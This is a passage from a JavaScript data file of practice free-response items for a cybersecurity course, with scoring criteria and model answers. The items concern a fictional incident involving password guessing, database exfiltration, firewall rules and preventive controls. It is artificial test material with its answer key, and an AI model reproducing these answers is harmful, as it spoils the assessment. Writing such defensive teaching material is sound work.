    earns: "Says the database of player information, with the backup at 03:07:09 or the mail at 03:09:38 as evidence.",
    yes: [
      "A copy of the registration database (players' names, birth dates, and parents' phone numbers), saved as /tmp/registrations.sql at 03:07:09 and mailed at 03:09:38.",
    ],
    no: [
      "Say data with no kind of data and no evidence.",
      "Name the password that was guessed.",
    ],
    example: "The registration database. At 03:07:09 lgadmin saved a DATABASE BACKUP to /tmp/registrations.sql, and at 03:09:38 that file was mailed, two seconds before the log line at 03:09:40.",
    notExample: "Some files.",
  },
  {
    id: "pfr2-g1", skill: "firewalls", type: "fr", set: "pfr2-league", part: "G", sub: "i", scale: 1,
    lead: "The server still needs to send its confirmation emails through 192.0.2.25.",
    prompt: "Write one outbound rule change that would have stopped this transfer without stopping the confirmation emails. Give all seven columns.",
    earns: "Changes rule 5 to ALLOW out TCP from 203.0.113.80 to 192.0.2.25 on port 25, or an equal change with every column right.",
    yes: [
      "Rule 5, ALLOW, out, TCP, from 203.0.113.80, to 192.0.2.25, port 25. Then rule 7 blocks the line to 203.0.113.200.",
    ],
    no: [
      "Block all outbound email, which stops the confirmation emails.",
      "Leave To as any on port 25.",
      "Write an inbound rule.",
    ],
    example: "Rule 5, ALLOW, out, TCP, from 203.0.113.80, to 192.0.2.25, port 25. The confirmation emails still work, and the connection to 203.0.113.200 at 03:09:40 would have reached rule 7 and been blocked.",
    notExample: "Block email.",
  },
  {
    id: "pfr2-h1", skill: "controls", type: "fr", set: "pfr2-league", part: "H", sub: "i", scale: 1,
    lead: "The sign-in for lgadmin was OK at 03:05:44 after six failed sign-ins.",
    prompt: "Name one control, other than the rule you wrote in part B, that would have stopped the sign-in. Classify it by function (preventive, detective, corrective, deterrent, or compensating) and give a reason.",
    earns: "Names a control that would have stopped the sign-in and gives its function correctly with a reason.",
    yes: [
      "An account lockout after a few failed sign-ins: preventive, because lgadmin locks before the seventh try at 03:05:44.",
      "An IPS that drops an address after repeated failed sign-ins: preventive, because it blocks 203.0.113.114 before the right password is found.",
      "Multifactor authentication for admin accounts: preventive, because a guessed password alone would not get in.",
    ],
    no: [
      "Name a control with no function, or the wrong function (an alert that only reports the guessing is detective and would not have stopped it).",
      "Name a longer password with no way it would stop the sign-in.",
      "Repeat the rule from part B.",
    ],
    example: "An account lockout after five failed sign-ins. It is preventive, because it would lock lgadmin after the fifth failure at 03:05:35, and the right password at 03:05:44 would not have worked.",
    notExample: "Preventive.",
  },
];

export const sets = [set1, set2];

export default {
  forms: [
    { id: "pfr1", name: "Practice Free Response 1", group: "Practice free response", date: "2026-12-09", items: it1 },
    { id: "pfr2", name: "Practice Free Response 2", group: "Practice free response", date: "2026-12-09", items: it2 },
  ],
};
